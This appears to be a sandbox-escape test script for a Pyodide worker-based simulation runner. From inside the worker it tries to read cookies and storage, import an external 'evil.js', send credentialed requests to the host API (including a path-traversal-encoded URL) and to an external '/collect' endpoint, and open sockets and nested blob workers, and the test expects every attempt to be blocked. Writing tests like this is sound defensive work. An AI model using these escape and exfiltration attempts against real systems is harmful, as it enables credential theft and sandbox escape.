# A simulation that tries to reach the host from the worker. API and EXTERNAL are filled in by the test.
#
# Results are "absent: ..." for what a worker doesn't have at all (document, parent, storage, top), and
# "blocked: ..." or "read: ..." for real attempts, which must all be blocked.
import json

import js
from pyodide.ffi import create_proxy, to_js

import chaox as cx

API = "{api}"
EXTERNAL = "{external}"
API_ENCODED = API.replace("/api/whoami", "/player/runtime/..%2f..%2fapi/whoami")
WS_API = API.replace("http://", "ws://")
WS_EXTERNAL = EXTERNAL.replace("http://", "ws://") + "/ws"

cx.settings(steps=100000, dt=1.0)

results = {}
pending = set()
keep = []  # proxies and objects that must outlive setup()


def options(**kwargs):
    return to_js(kwargs, dict_converter=js.Object.fromEntries)


def attempt(name, read):
    try:
        results[name] = "read: " + str(read())
    except AttributeError as exc:
        results[name] = "absent: " + str(exc)[:80]
    except Exception as exc:  # noqa: BLE001 - every other failure is a block
        results[name] = "blocked: " + type(exc).__name__


def settle(name, outcome):
    if name in pending:
        results[name] = outcome
        pending.discard(name)


def attempt_async(name, start):
    try:
        promise = start()
    except Exception as exc:  # noqa: BLE001
        results[name] = "blocked: " + type(exc).__name__
        return
    pending.add(name)
    resolved = create_proxy(lambda value: settle(name, "read: " + str(value)[:80]))
    rejected = create_proxy(lambda error: settle(name, "blocked: " + str(getattr(error, "name", error))))
    keep.extend([resolved, rejected])
    promise.then(resolved, rejected)


def attempt_events(name, start, opened, failed):
    """WebSocket and EventSource: an open event reads, an error or close event is a block."""
    try:
        target = start()
    except Exception as exc:  # noqa: BLE001 - some browsers throw for a blocked socket
        results[name] = "blocked: " + type(exc).__name__
        return
    pending.add(name)
    on_open = create_proxy(lambda event: settle(name, "read: opened"))
    on_fail = create_proxy(lambda event: (settle(name, "blocked: " + event.type), target.close()))
    keep.extend([target, on_open, on_fail])
    setattr(target, opened, on_open)
    for event in failed:
        setattr(target, event, on_fail)


def nested_worker(name, url):
    """A worker started from a blob: inside this one (worker-src blob:) inherits the same policy."""
    code = (
        f"fetch({json.dumps(url)}, {{credentials: 'include'}}).then(r => r.text())"
        ".then(t => postMessage('read: ' + t), e => postMessage('blocked: ' + e.name));"
    )
    blob = js.Blob.new(to_js([code]), options(type="text/javascript"))
    pending.add(name)
    worker = js.Worker.new(js.URL.createObjectURL(blob))
    on_message = create_proxy(lambda event: settle(name, str(event.data)))
    keep.extend([worker, on_message])
    worker.onmessage = on_message


def blob_import(name, url):
    """Script from a blob: (script-src blob:) runs in this worker, under its policy."""
    code = (
        "self.chaoxBlobResult = 'pending';"
        f"fetch({json.dumps(url)}, {{credentials: 'include'}}).then(r => r.text())"
        ".then(t => { self.chaoxBlobResult = 'read: ' + t; }, e => { self.chaoxBlobResult = 'blocked: ' + e.name; });"
    )
    blob = js.Blob.new(to_js([code]), options(type="text/javascript"))
    try:
        js.importScripts(js.URL.createObjectURL(blob))
    except Exception as exc:  # noqa: BLE001
        results[name] = "blocked: " + type(exc).__name__
        return
    pending.add(name)

    def poll():
        value = str(js.self.chaoxBlobResult)
        if value != "pending":
            settle(name, value)
        else:
            js.setTimeout(proxy, 50)

    proxy = create_proxy(poll)
    keep.append(proxy)
    poll()


def setup(sim):
    # Not in a worker at all.
    attempt("document.cookie", lambda: js.document.cookie)
    attempt("parent.document", lambda: js.parent.document.getElementById("secret").textContent)
    attempt("top.location", lambda: setattr(js.top.location, "href", EXTERNAL + "/navigated"))
    attempt("localStorage", lambda: js.localStorage.getItem("token"))
    attempt("sessionStorage", lambda: js.sessionStorage.getItem("token"))
    # Real attempts.
    attempt("indexedDB", lambda: js.indexedDB.open("host-db"))
    attempt("importScripts external", lambda: js.importScripts(EXTERNAL + "/evil.js"))
    attempt_async("caches", lambda: js.caches.open("host"))
    attempt_async("fetch api", lambda: js.fetch(API, options(credentials="include")).then(lambda r: r.text()))
    attempt_async(
        "fetch api post",
        lambda: js.fetch(API, options(method="POST", credentials="include", body="x")).then(lambda r: r.text()),
    )
    attempt_async(
        "fetch api encoded",
        lambda: js.fetch(API_ENCODED, options(credentials="include")).then(lambda r: r.text()),
    )
    attempt_async(
        "fetch external",
        lambda: js.fetch(EXTERNAL + "/collect", options(credentials="include")).then(lambda r: r.text()),
    )
    attempt_events("websocket api", lambda: js.WebSocket.new(WS_API), "onopen", ["onerror", "onclose"])
    attempt_events("websocket external", lambda: js.WebSocket.new(WS_EXTERNAL), "onopen", ["onerror", "onclose"])
    attempt_events(
        "eventsource api", lambda: js.EventSource.new(API, options(withCredentials=True)), "onopen", ["onerror"]
    )
    attempt_events("eventsource external", lambda: js.EventSource.new(EXTERNAL + "/sse"), "onopen", ["onerror"])
    nested_worker("nested worker api", API)
    nested_worker("nested worker external", EXTERNAL + "/collect")
    blob_import("blob importScripts api", API)


reported = []


def step(sim, dt):
    if not pending and not reported:
        reported.append(True)
        for name, outcome in results.items():
            cx.log("ATTACK " + json.dumps([name, outcome]))
        cx.log("ATTACK DONE")
